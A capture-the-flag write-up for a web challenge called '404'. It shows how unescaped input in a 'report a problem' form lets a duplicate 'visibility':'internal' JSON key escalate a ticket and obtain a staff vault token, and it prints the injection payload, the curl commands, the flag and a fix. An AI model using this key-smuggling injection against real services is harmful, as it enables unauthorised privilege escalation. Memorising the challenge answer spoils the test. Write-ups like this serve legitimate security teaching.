# web/404

*Challenge prompt: [question.md](question.md) - [screenshot](question.jpg)*


**Category:** web
**Service:** `http://34.100.195.217:8082`
**Flag:** `Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}`

The whole site is a joke 404 page. The only interactive thing on it is a little
"report a problem" form, so that's where I started.

## Watching the form

I opened devtools, submitted the form once, and saw it POST JSON to
`/api/report` with the team token in a header:

```bash
curl -s http://34.100.195.217:8082/api/report \
  -H 'X-Team-Token: <team token>' \
  -H 'Content-Type: application/json' \
  --data '{"message":"hello"}'
```

```json
{"ok":true,"status":"received",
 "ticket":{"note":"hello","reporter":"Flaggers United","visibility":"public"}}
```

So my message lands in `note`, and the ticket is `public`. Viewing source I also
spotted `/static/triage.js`, a staff panel that talks to `/api/vault/*` using a
signed `X-Vault` header. So the game is: get my ticket marked **internal** and
the server will trust me with a vault token.

## The bug

Look at how the ticket comes back:

```
{"reporter":"Flaggers United","visibility":"public","note":"<message>"}
```

That `<message>` is my input dropped straight into the JSON string - no escaping.
So I close the `note` string early and append my own `visibility` key:

```
x", "visibility":"internal", "note":"x
```

The server-side string becomes:

```json
{"reporter":"Flaggers United","visibility":"public","note":"x",
 "visibility":"internal","note":"x"}
```

Duplicate keys, and whatever parser they use keeps the **last** one, so
`visibility` ends up `internal`. I sent that:

```bash
curl -s http://34.100.195.217:8082/api/report \
  -H 'X-Team-Token: <team token>' -H 'Content-Type: application/json' \
  --data '{"message":"x\", \"visibility\":\"internal\", \"note\":\"x"}'
```

and the response escalated the ticket and handed me a `staff.vault` token.

## Cashing it in

With that token as `X-Vault` I hit the staff endpoints:

```bash
curl -s http://34.100.195.217:8082/api/vault/me \
  -H 'X-Team-Token: <team token>' -H 'X-Vault: <vault token>'
curl -s http://34.100.195.217:8082/api/vault/unhide \
  -H 'X-Team-Token: <team token>' -H 'X-Vault: <vault token>' \
  -H 'Content-Type: application/json' --data '{}'
```

`/api/vault/me` already leaks the team's own flag, and `unhide` confirms it:

```json
{"ok":true,"flag":"Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}"}
```

Full chain in [`solve.py`](solve.py).

## Fix

Build JSON with a real serializer instead of string concatenation, reject
duplicate keys, and don't keep authorization state in a user-controlled field.
